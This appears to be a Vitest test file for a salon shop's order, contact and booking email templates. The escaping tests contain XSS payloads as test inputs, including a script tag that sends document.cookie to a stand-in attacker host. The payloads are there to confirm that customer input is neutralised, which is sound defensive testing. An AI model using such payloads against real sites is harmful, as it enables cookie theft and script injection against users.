import { describe, expect, it } from "vitest";

import {
  bookingSalonEmail,
  contactSalonEmail,
  orderCustomerEmail,
  orderSalonEmail,
  type OrderEmailData,
} from "@/lib/email-templates";

/**
 * The HTML part of each message.
 *
 * Two things are worth a test here. The first is escaping: names, addresses,
 * notes and message bodies are all typed by the public and land in this
 * markup, and an inbox is exactly where someone reads fast and trusts what
 * they see. The second is that the information the salon acts on survives into
 * the markup at all.
 */

const order: OrderEmailData = {
  reference: "ORD-7QK3M2",
  brand: "salon",
  name: "Asha Shrestha",
  phone: "9801234567",
  email: "asha@example.com",
  delivery: "delivery",
  address: "Jhamsikhel, near the bakery",
  notes: "Please call before delivery",
  subtotal: 4950,
  lines: [
    { name: "Bond Repair Shampoo", price: 1650, quantity: 2, variant: { Size: "300ml" } },
    { name: "Deep Repair Mask", price: 1650, quantity: 1, variant: null },
  ],
};

describe("the salon's order email", () => {
  const { html } = orderSalonEmail(order);

  it("carries everything needed to fulfil and get paid", () => {
    expect(html).toContain("ORD-7QK3M2");
    expect(html).toContain("Asha Shrestha");
    expect(html).toContain("Bond Repair Shampoo");
    expect(html).toContain("Rs. 4,950");
    expect(html).toContain("Jhamsikhel, near the bakery");
    expect(html).toContain("Please call before delivery");
  });

  it("makes the phone number tappable, which is how the salon confirms", () => {
    expect(html).toContain('href="tel:9801234567"');
    expect(html).toContain('href="mailto:asha@example.com"');
  });

  it("is a complete document with a preheader", () => {
    expect(html.startsWith("<!doctype html>")).toBe(true);
    expect(html).toContain("Rs. 4,950"); // the preheader summarises the total
  });

  it("omits the notes row when there are none", () => {
    expect(orderSalonEmail({ ...order, notes: undefined }).html).not.toContain("Notes");
  });
});

describe("escaping", () => {
  it("neutralises markup a customer typed into their name", () => {
    const { html } = orderSalonEmail({
      ...order,
      name: '<img src=x onerror="alert(1)">Mallory',
    });

    expect(html).not.toContain("<img src=x");
    expect(html).toContain("&lt;img src=x");
  });

  it("neutralises markup in a contact message body", () => {
    const { html } = contactSalonEmail({
      reference: "MSG-7QK3M2",
      name: "Mallory",
      email: "m@example.com",
      subject: "other",
      message: "<script>fetch('https://evil.example/'+document.cookie)</script>",
    });

    expect(html).not.toContain("<script>");
    expect(html).toContain("&lt;script&gt;");
  });

  it("neutralises a quote-break attempt in an address", () => {
    const { html } = orderSalonEmail({
      ...order,
      address: '" onmouseover="alert(1)',
    });

    expect(html).not.toContain('onmouseover="alert(1)"');
    expect(html).toContain("&quot;");
  });
});

describe("the customer's order email", () => {
  const { html } = orderCustomerEmail(order);

  it("keeps the promise the checkout makes", () => {
    expect(html).toMatch(/have not been charged/i);
    for (const method of ["eSewa", "Khalti", "bank transfer", "cash"]) {
      expect(html).toContain(method);
    }
  });

  it("gives the salon's address back when collecting instead", () => {
    const pickup = orderCustomerEmail({ ...order, delivery: "pickup" }).html;

    expect(pickup).toContain("Jhamsikhel Road");
    expect(pickup).not.toContain("near the bakery");
  });
});

describe("the salon's booking email", () => {
  const { html } = bookingSalonEmail({
    reference: "ART-7QK3M2",
    name: "Asha Shrestha",
    phone: "9801234567",
    serviceName: "Women's cut & style",
    date: "2026-09-12",
    time: "morning",
    stylist: "Sabina Rai",
  });

  it("leads with the service, the date and a way to call", () => {
    // The name, never the id: nobody should decode svc-hair-cut-women.
    expect(html).toContain("Women&#39;s cut &amp; style");
    expect(html).not.toContain("svc-");
    expect(html).toContain("Sat, 12 Sept 2026");
    expect(html).toContain('href="tel:9801234567"');
    expect(html).toContain("Sabina Rai");
  });

  it("says plainly that the slot is not held", () => {
    expect(html).toMatch(/not a confirmed appointment/i);
  });
});
